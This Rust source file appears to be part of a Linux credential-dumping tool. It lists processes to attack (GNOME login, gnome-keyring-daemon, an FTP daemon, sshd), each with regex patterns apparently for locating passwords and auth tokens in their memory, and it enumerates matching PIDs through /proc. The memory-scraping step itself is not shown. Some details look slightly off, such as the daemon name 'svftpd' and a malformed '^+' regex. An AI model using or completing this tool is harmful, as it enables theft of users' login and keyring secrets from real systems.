use std::{fs, io::Read, process::exit};

use regex::Regex;
use serde::{Deserialize, Serialize};


#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Target<> {
    pub pids: Vec<i32>,
    pub name: String,
    pub source: String,
    pub patterns: Vec<String>,
}

pub fn init_deafult_targets() -> Vec<Target> {
    let gdpwd = Target {
        pids: Vec::new(),
        name: "gdm-password".to_string(),
        source: "[SYSTEM - GNOME]".to_string(),
        patterns: vec![r"^_pammodutil_getpwnam_root_1$".to_string(), r"^gkr_system_authtok$".to_string()],
    };

    let gkrng = Target {
        pids: Vec::new(),
        name: "gnome-keyring-daemon".to_string(),
        source: "[SYSTEM - GNOME]".to_string(),
        patterns: vec![r"^+libgck\\-1.so\\.0$".to_string(), r"libgcrypt\\.so\\..+$".to_string()],
    };

    let svftpd = Target {
        pids: Vec::new(),
        name: "svftpd".to_string(),
        source: "[SYSTEM - VSFTPD]".to_string(),
        patterns: vec![r"^::.+\\:[0-9]{1,3}\\.[0-9]{1,3}\\.[0-9]{1,3}\\.[0-9]{1,3}$".to_string()],
    };

    let sshd = Target {
        pids: Vec::new(),
        name: "sshd".to_string(),
        source: "[SYSTEM - SSH]".to_string(),
        patterns: vec![r"^sudo.+".to_string()],
    };

    vec![gdpwd, gkrng, svftpd, sshd]
}

pub fn get_target_pids(targets: &mut Vec<Target>) {
    let pid_reg = Regex::new(r"[0-9]{1,}").unwrap();
    if let Ok(entries) = fs::read_dir("/proc") {
        for entry in entries {
            if let Ok(entry) = entry {
                let pid = entry.file_name();
                if !pid_reg.is_match(pid.to_str().unwrap()) {
                    continue;
                }
                let pid = pid.to_str().unwrap();
                let filename = format!("/proc/{}/cmdline", pid);

                if let Ok(mut file) = fs::File::open(filename) {
                    let mut content = String::new();
                    let _ = file.read_to_string(&mut content);
                    if content.is_empty() {
                        continue;
                    }
                    for target in &mut *targets {
                       
                        if content.contains(&target.name) {
                            target.pids.push(pid.parse::<i32>().unwrap());
                            println!("[+]Found {} {}", &target.source, &target.name)
                        }
                    }
                } else {
                    println!("Cannot read /proc/{}/cmdline", pid);
                    exit(1);
                }
            }
        }
    } else {
        println!("[!!!] /proc access denied!!!");
        exit(1);
    }
}
